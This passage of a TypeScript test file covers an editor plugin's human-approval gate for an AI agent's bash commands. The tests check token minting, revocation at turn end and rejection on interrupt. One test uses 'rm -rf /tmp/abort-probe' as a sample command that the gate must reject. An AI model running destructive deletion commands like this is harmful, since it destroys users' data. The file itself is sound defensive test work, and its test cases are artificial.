    expect(String(e(editor, `(fikra/approvals/fikra-approval-json-command ${detail})`).value))
      .toBe('echo \"hi\" there');
  });
});

describe("r86 — once-per-scope minting + abort settles the parked mediate", () => {
  beforeEach(() => { confirmationService.reset(); });

  test("mint gates: not-live scope denied; live scope mints ONCE; repeat denied (codex r85/r86 P1s)", async () => {
    const editor = await l2setup();
    // A scope whose turn is NOT live (another thread / not running) is
    // refused at MINT time — no token can be held for a future turn.
    expect(String(e(editor, '(confirmation-token-mint "fikra" "forge/1")').value)).toBe("null");
    // The LIVE scope (main/1, turn begun, running) mints — the adapter's
    // own path...
    const first = e(editor, '(confirmation-token-mint "fikra" "main/1")');
    expect(first.value).toBeTruthy();
    // ...and only ONCE: a repeat for the same scope yields NIL.
    expect(String(e(editor, '(confirmation-token-mint "fikra" "main/1")').value)).toBe("null");
  });

  test("multi-use within the turn: the token RE-ARMS after a settle — the second gated action prompts (codex r86 P2)", async () => {
    const editor = await l2setup();
    const token = String(e(editor, '(confirmation-token-mint "fikra" "main/1")').value);
    // First action parks + resolves.
    const p1 = mediate(token, "bash", "first command");
    expect(String(e(editor, "(fikra/approvals/fikra-approval-pending-p)").value)).toBe("true");
    e(editor, "(fikra/approvals/fikra-approval-answer-allow)");
    expect((await p1).decision).toBe("allow");
    // The SAME token gates the SECOND action (used to be stale-token).
    const p2 = mediate(token, "bash", "second command");
    expect(String(e(editor, "(fikra/approvals/fikra-approval-pending-p)").value)).toBe("true");
    e(editor, "(fikra/approvals/fikra-approval-answer-reject)");
    expect((await p2).decision).toBe("reject");
    // Turn end REVOKES: a third arrival with the dead token is rejected
    // pre-prompt (unknown-token).
    (await import("../../src/editor/api/confirmation-service.ts")).confirmationService.revokeToken(token);
    const p3 = mediate(token, "bash", "after the turn");
    expect((await p3).decision).toBe("reject");
    expect((await p3).scope).toBe("unknown-token");
  });

  test("a DECLINED mint disarms: args omit the L2 flags entirely (codex r87 P1)", async () => {
    const editor = await l2setup();
    e(editor, "(require-module fikra/backend-claude)");
    e(editor, '(fikra/backend-claude/fikra-claude-set-approvals-override "on")');
    // OCCUPY the live scope — the adapter's own mint is then declined.
    expect(String(e(editor, '(confirmation-token-mint "fikra" "main/1")').value)).not.toBe("null");
    expect(String(e(editor, "(fikra/backend-claude/fikra-claude-write-mcp-config)").value)).toBe("null");
    // Honest degradation: the args carry NO --mcp-config and NO
    // permission-prompt-tool (the old code armed on nil and handed
    // claude a dead permission tool).
    const args = (e(editor, '(fikra/backend-claude/fikra-backend-claude-args "q" nil)').value as { value: string }[]).map((v) => String(v.value));
    expect(args).not.toContain("--mcp-config");
    expect(args).not.toContain("--permission-prompt-tool");
  });

  test("the focused turn-end REVOKES the token (the sentinel path — codex r87 P2)", async () => {
    const editor = await l2setup();
    e(editor, "(require-module fikra/backend-claude)");
    e(editor, '(fikra/backend-claude/fikra-claude-set-approvals-override "on")');
    const token = String(e(editor, "(fikra/backend-claude/fikra-claude-write-mcp-config)").value);
    expect(token).toMatch(/^[0-9a-f]{48}$/);
    // The stored token exists; the focused-end revoke (what the sentinel
    // calls on exit 0) kills it.
    expect(String(e(editor, "(fikra/backend-claude/fikra-claude-revoke-thread-token \"main\")").value)).not.toBe("null");
    const after = await mediate(token, "bash", "post-turn arrival");
    expect(after.decision).toBe("reject");
    expect(after.scope).toBe("unknown-token"); // pre-prompt — never a handler call
  });

  test("a HEADLESS interrupt still unblocks the bridge (cancel is the policy-free denial direction — codex r86 P2)", async () => {
    const editor = await l2setup();
    e(editor, "(require-module fikra/chat)");
    const token = String(e(editor, '(confirmation-token-mint "fikra" "main/1")').value);
    const parked = mediate(token, "bash", "headless abort probe");
    expect(String(e(editor, "(fikra/approvals/fikra-approval-pending-p)").value)).toBe("true");
    confirmationService.resolverHint = "headless"; // even the interrupt is eval-spawned
    e(editor, "(fikra/chat/fikra-turn-interrupt)");
    expect(String(e(editor, "(fikra/approvals/fikra-approval-pending-p)").value)).toBe("null");
    const settled = await parked;
    expect(settled.decision).toBe("reject"); // NOT left parked to timeout
    confirmationService.resolverHint = "interactive";
  });

  test("C-g (turn-interrupt) settles a parked mediate as rejected — no approval state outlives the turn (codex r85 P2)", async () => {
    const editor = await l2setup();
    e(editor, "(require-module fikra/chat)");
    const token = String(e(editor, '(confirmation-token-mint "fikra" "main/1")').value);
    const parked = mediate(token, "bash", "rm -rf /tmp/abort-probe");
    expect(String(e(editor, "(fikra/approvals/fikra-approval-pending-p)").value)).toBe("true");
    expect(String(e(editor, "(fikra/thread/fikra-thread-status)").value)).toBe("confirming");
    e(editor, "(fikra/chat/fikra-turn-interrupt)");
    // Pending cleared; the parked RPC settled as reject.
    expect(String(e(editor, "(fikra/approvals/fikra-approval-pending-p)").value)).toBe("null");
    const settled = await parked;
    expect(settled.decision).toBe("reject");
    e(editor, "(fikra/event/fikra-event-rebuild-fikra-buffer)");
    expect(String(e(editor, "(buffer-text)").value)).toContain("rejected");
  });
});
